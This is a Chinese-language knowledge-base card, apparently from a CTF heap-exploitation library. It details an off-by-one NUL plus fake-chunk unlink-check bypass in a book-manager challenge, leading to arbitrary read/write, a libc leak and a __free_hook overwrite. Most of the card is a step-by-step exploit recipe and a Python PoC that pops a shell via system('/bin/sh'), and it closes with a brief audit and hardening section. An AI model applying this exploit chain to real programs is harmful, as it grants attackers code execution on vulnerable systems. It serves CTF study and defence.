---
id: binary-pwn-heap-offbyone-unlink-check-bypass-descptr-rewrite-arb-rw-freehook-system
title: off-by-one NUL 清 PREV_INUSE + 伪造 chunk 过 unlink 检查：FD/BK 取 description 字段位置减 0x18/0x10 让检查自指，unlink 改写自身指针后任意读写，unsorted 泄 libc 改 __free_hook 为 system
type: scenario
domain: binary
path: binary/pwn/heap
technique: offbyone-unlink-check-bypass-descptr-rewrite-arb-rw-freehook-system
tags:
- pwn
- heap
- off-by-one
- null-byte
- prev-inuse
- unlink
- unlink-check-bypass
- fake-chunk
- arbitrary-read-write
- unsorted-bin
- libc-leak
- free-hook
- system
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-15'
verification:
  verified_by: V1279
  verified_at: '2026-12-15T00:46:39+08:00'
  notes: 已对照原文全文核对：0x108 描述块伪造 size=0x101 chunk+末尾 p64(0x100) 改下一块 prev_size、NUL 清 PREV_INUSE(0x101->0x100)、FD=ptr-0x18/BK=ptr-0x10 自指过 unlink 检查、*(ptr) 变 ptr-0x18 后 edit(4) 改写自身结构体、heap_base+0x1e0 unsorted 泄 libc(-0x3c4b78)、__free_hook 写 system 后 remove(6) 均与原文 exp/调试输出一致；原文无图；未标版本；未本机复跑。
url: /docs/binary/pwn/heap/binary-pwn-heap-offbyone-unlink-check-bypass-descptr-rewrite-arb-rw-freehook-system/
draft: false
kb_aliases:
- unlink 检查绕过
- FD->bk == P 自指
- 伪造 chunk 改 description 指针
- off-by-one unlink
- book 管理器 unlink
- __free_hook 改 system
- b00ks unlink
---

## 一句话结论

在同一书本管理堆题中，先用作者名 off-by-one NUL 泄露堆地址；再在记录 4 的描述缓冲（请求 0x108 字节，可用 0x108）里伪造一个 size=0x101 的空闲 chunk 并写满 0x108 字节：最后一个 qword 把下一块（记录 5 的描述块）的 prev_size 改成 0x100，提交时多写的 NUL 又把该块 size 的低字节清零（0x101→0x100，清掉 PREV_INUSE）。随后 free 记录 5 触发向前合并，unlink 伪造块 P 时取 `FD = ptr-0x18`、`BK = ptr-0x10`，使 `FD->bk` 和 `BK->fd` 都落在记录 4 结构体的 description 指针字段 `ptr` 上，而该字段此刻恰等于 P，从而通过 `FD->bk == P && BK->fd == P` 检查；unlink 结束把 `ptr` 改成 `ptr-0x18`，后续 edit(4) 就能改写记录 4 自身的结构体字段，得到任意读写；把某条记录的 description 指针指到合并后 unsorted 块的 fd（main_arena）泄 libc，最后把 `__free_hook` 写成 `system` 并 free 内容为 `/bin/sh` 的记录触发。

## 原理

- **漏洞原语**：输入函数读满 n 字节后还会在 `a1[n]` 处再读一个字节，读到换行即 break 并执行 `*buf = 0` —— 提交长度恰为 n 字节（后跟换行）时向缓冲区末尾多写一个 NUL。作者名（0x20 字节）用它泄露相邻堆指针 `first_heap`；编辑描述（长度等于记录里保存的 size）用它清掉下一块 size 的低字节。
- **伪造 chunk**：记录 4 的 description 申请 0x108 字节。malloc 实际 chunk size 为 0x110（size 字段 0x111），可用区为 chunk size − 8 = 0x108（包含下一块的 prev_size 8 字节）。
  - `edit(4, payload)` 在描述缓冲（即伪造块 P 的起点）写：`p64(0) + p64(0x101)`（prev_size=0，size=0x101，伪造一个 0x100 的空闲 chunk），随后 `p64(ptr-0x18) + p64(ptr-0x10)` 作为 P 的 fd/bk，再填 `0xe0` 字节 0；
  - 最后的 `p64(0x100)` 落在偏移 0x100——即下一块（记录 5 的描述块）的 prev_size 字段，被改成 0x100（恰好等于伪造块 P 的大小，合并时用它向前找到 P）；
  - payload 长度正好 0x108 = 缓冲区可用长度，发送时的换行被读入 `a1[0x108]` 后又被 `*buf = 0` 覆盖，于是下一块 size 字段最低字节被清 0：0x101 → 0x100，PREV_INUSE 被清掉。
- **unlink 完整性检查自指**：glibc unlink 先检查 `FD->bk == P && BK->fd == P`。取 `FD = ptr-0x18`、`BK = ptr-0x10`（ptr 为记录 4 结构体 description 指针字段的地址），则 `FD->bk` 的地址 `FD+0x18 = ptr`、`BK->fd` 的地址 `BK+0x10 = ptr`，两处都是同一个字段；而该字段在 unlink 前正好保存 P（记录 4 的 description 指针指向 P），所以检查通过。
- **unlink 的写回效果**：检查通过后 unlink 执行 `FD->bk = BK`（即 `*(ptr) = ptr-0x10`）再 `BK->fd = FD`（即 `*(ptr) = ptr-0x18`），同一地址最终被写成 `ptr-0x18`。记录 4 的 description 指针因此变成 `ptr-0x18`——落在记录 4 结构体 chunk 的 size 字段附近。
- **篡改结构体得任意读写**：edit(4) 写的是 description 指针指向的地址，此时该指针为 `ptr-0x18`。`edit(4, p64(0x30) + p64(4) + p64(first_heap+0x40)*2)` 从 `ptr-0x18` 依次覆盖：chunk 大小字段（0x31→0x30）、id=4、name 与 description 指针都改成 `first_heap+0x40`（即记录 6 结构体的 description 指针字段地址）。之后 edit(4) 就等价于写记录 6 的 description 指针，形成任意地址写。
- **libc 泄露**：free 记录 5 时与伪造块向前合并出一个 0x201 的 unsorted chunk，其 fd/bk 被写成 main_arena 指针（原文环境位于 `heap_base+0x1e0`）。`edit(4, p64(heap_base+0x1e0))` 把记录 6 的 description 指针指向 here，`print` 记录 6 即读出 main_arena 指针：`libc_base = leak - 0x3c4b78`。
- **收尾**：`edit(4, p64(free_hook) + p64(0x200))` 把记录 6 的 description 指针设为 `__free_hook`（顺带把记录 6 的 size 写成 0x200）；`edit(6, p64(system))` 把 system 写入 `__free_hook`；记录 6 的 name 内容是 `/bin/sh\x00`，`remove(6)` 调用 free 时先触发 `__free_hook` → `system("/bin/sh")`。
- **辅助技巧**：开头连续 remove 两条 0x20 小块，利用 free 后 malloc 的复用把记录 6 的结构体挤到前面固定位置；计算时先取 `first_heap - 0x80` 作 heap_base 锚点再加偏移；申请 0x108 实际 chunk size 为 0x110（size 字段 0x111），下一块的 prev_size 空间可被本块使用（未 free 时 prev_size 无意义）。
- **边界**：依赖 glibc 2.23 一类有 unlink 检查且按 prev_size 向前合并的版本、`__free_hook` 可用；需要 `*(ptr) == P`（ptr 处恰好保存伪造块地址）；若堆布局/字段地址变化，要重新选 FD/BK 的基准 ptr。

## 触发条件

- 输入函数在提交长度恰等于缓冲区大小时多写一个 NUL（可用于清下一 chunk 的 PREV_INUSE，也可用于泄露相邻指针）。
- 程序用 `{id, name*, description*, size}` 结构体管理记录，edit 按记录里保存的 size 读取（可被精确写满到可用区末尾），能把描述块写到下一个 chunk 的 prev_size 并清其 size 低位。
- 能 free（记录 5）触发向后合并；伪造块 P 的 fd/bk 指向的地址 `ptr` 处恰好保存着 P（即记录的 description 指针字段）。
- 合并后的 unsorted chunk 的 fd/bk 是 main_arena 指针，可经某条记录的 description 指针泄露 libc。
- `__free_hook` 存在且可写；有名称内容可控为 `/bin/sh` 的记录可被 free 触发。

## 利用步骤

1. 填满 0x20 字节作者名并创建小记录，打印作者名泄露 `first_heap`。
2. 创建并 remove 两条 0x20 记录让小块被复用（把记录 6 的结构体挤到前面）；再依次创建：记录 4（名称 0x20、描述 0x108）、记录 5（名称 0x20、描述 0x100-0x10）、记录 6（名称 `/bin/sh\x00`、描述 0x200）。
3. 按调试结果定 `heap_base = first_heap - 0x80`，`ptr = heap_base + 0x180`（记录 4 结构体 description 字段地址）。
4. `edit(4, p64(0) + p64(0x101) + p64(ptr-0x18) + p64(ptr-0x10) + b'\x00'*0xe0 + p64(0x100))`：描述缓冲开头放伪造 chunk P（size 0x101，fd/bk 设置成让 unlink 检查自指），末尾 8 字节覆盖记录 5 描述块的 prev_size 为 0x100；payload 长度正好 0x108，提交的换行被读入后写成 NUL，清掉记录 5 描述块 size 低字节（0x101→0x100）。
5. `remove(5)`：prev_inuse=0、prev_size=0x100 → 向前合并到 P 并 unlink(P)；`FD->bk==P && BK->fd==P` 两次都读 `*(ptr)`（此时等于 P）→ 通过；随后 `*(ptr)` 被写成 `ptr-0x18`：记录 4 的 description 指针变成 `ptr-0x18`。
6. `edit(4, p64(0x30) + p64(4) + p64(first_heap+0x40)*2)`：从 `ptr-0x18` 开始改写记录 4 结构体（chunk size、id、name/description 指针），把 name 和 description 都指向 `first_heap+0x40`（记录 6 结构体的 description 字段）。
7. `edit(4, p64(heap_base+0x1e0))`：把记录 6 的 description 指针指向合并后 unsorted 块的 main_arena 指针；`print` 记录 6 得到 libc 地址，`libc_base = leak - 0x3c4b78`。
8. `edit(4, p64(free_hook) + p64(0x200))` 把记录 6 的 description 指向 `__free_hook`；`edit(6, p64(system))` 写入 system；`remove(6)` 释放 name 为 `/bin/sh` 的记录触发 `system("/bin/sh")`。

## PoC

```python
# 关键步骤（完整脚本见原文）
io.sendlineafter(": ", "author".rjust(0x20, 'a'))
create(0x20, '11111', 0x20, 'b')            # 记录1：覆盖 NUL
printf(); io.recvuntil('Author: '); io.recvuntil("author")
first_heap = u64(io.recvline().strip().ljust(8, '\x00'))

create(0x20, "22222", 0x20, "desc buf")     # 2
create(0x20, "33333", 0x20, "desc buf")     # 3
remove(2); remove(3)                        # 复用小块，把记录6 结构体挤到前面
create(0x20, "33333", 0x108, 'overflow')    # 4
create(0x20, "44444", 0x100-0x10, 'target') # 5
create(0x20, "/bin/sh\x00", 0x200, 'to arbitrary read and write')  # 6

heap_base = first_heap - 0x80
ptr = heap_base + 0x180                     # 记录4 结构体 description 字段地址
payload = p64(0) + p64(0x101) + p64(ptr-0x18) + p64(ptr-0x10) + '\x00'*0xe0 + p64(0x100)
edit(4, payload)                            # 伪造 chunk + 清 PREV_INUSE（长度 0x108 的尾 NUL）
remove(5)                                   # unlink(P) -> *(ptr) = ptr-0x18

edit(4, p64(0x30) + p64(4) + p64(first_heap+0x40)*2)   # 改写记录4 自身结构体
edit(4, p64(heap_base + 0x1e0))             # 记录6 desc -> unsorted fd (main_arena)
printf()
content = ...                               # 读记录6 description
libc_base = u64(content.strip().ljust(8, '\x00')) - 0x3c4b78
system = libc_base + libc.symbols['system']
free_hook = libc_base + libc.symbols['__free_hook']
edit(4, p64(free_hook) + p64(0x200))
edit(6, p64(system))
remove(6)                                   # free(/bin/sh) -> system
```

（PoC 中 `heap_base`/`ptr`/`0x1e0`/`0x3c4b78` 均为原文环境下的调试偏移，需按本机堆布局与 libc 校正。）

## 变体与关联

- **变体**：同一“FD/BK 都落回指针字段本身”的思路可用于任何“字段里保存着 fake chunk 地址”的结构：把 FD 取字段地址-0x18、BK 取字段地址-0x10，过检查后把字段改写成向前偏移的指针，实现结构体自改写。目标块大小需离开 fastbin 范围（原文目标 0x100，fastbin 不触发合并/unlink）；落点可换成其它可写函数指针。
- **关联卡片**：[[binary-pwn-heap-offbyone-nul-pointer-lowbyte-fake-struct-arb-rw-onegadget]]（同题另一条 off-by-one 低字节伪造结构体路线）、[[binary-pwn-heap-glibc223-unsafe-unlink-chunks-array-got-system]]、[[binary-pwn-heap-glibc228-offby-null-prev-size-unlink-overlap]]、[[binary-pwn-heap-smallcontainer-offby-null-unlink-overlap-tcache-freehook]]、[[binary-pwn-heap-glibc235-offby-null-unlink-chunks-array-stack-rop]]。
- **边界**：需要伪造块 P 的地址恰好等于结构体里保存该块地址的字段值（否则 `FD->bk == P` 检查失败）；glibc 2.29+ 新增 prev_size 一致性检查及其它强化会改变可行性；高版本无 `__free_hook`。

## 检测与防御

- **代码审计**：关注输入函数读满长度后是否多写终止符；核对 malloc 请求大小、实际 chunk 大小与可用区的差异（request 0x108 → chunk 0x110，可用 0x108 含下一块 prev_size）。
- **结构设计**：记录结构体不要直接保存会被 unlink 读写的堆指针，或保存校验副本；对 `prev_size`/`PREV_INUSE` 做完整性校验（高版本 glibc 已加）。
- **加固**：升级 glibc（unlink 检查强化、无 `__free_hook`）；开启 ASan 捕获 off-by-one；严格校验 edit 的长度与边界。
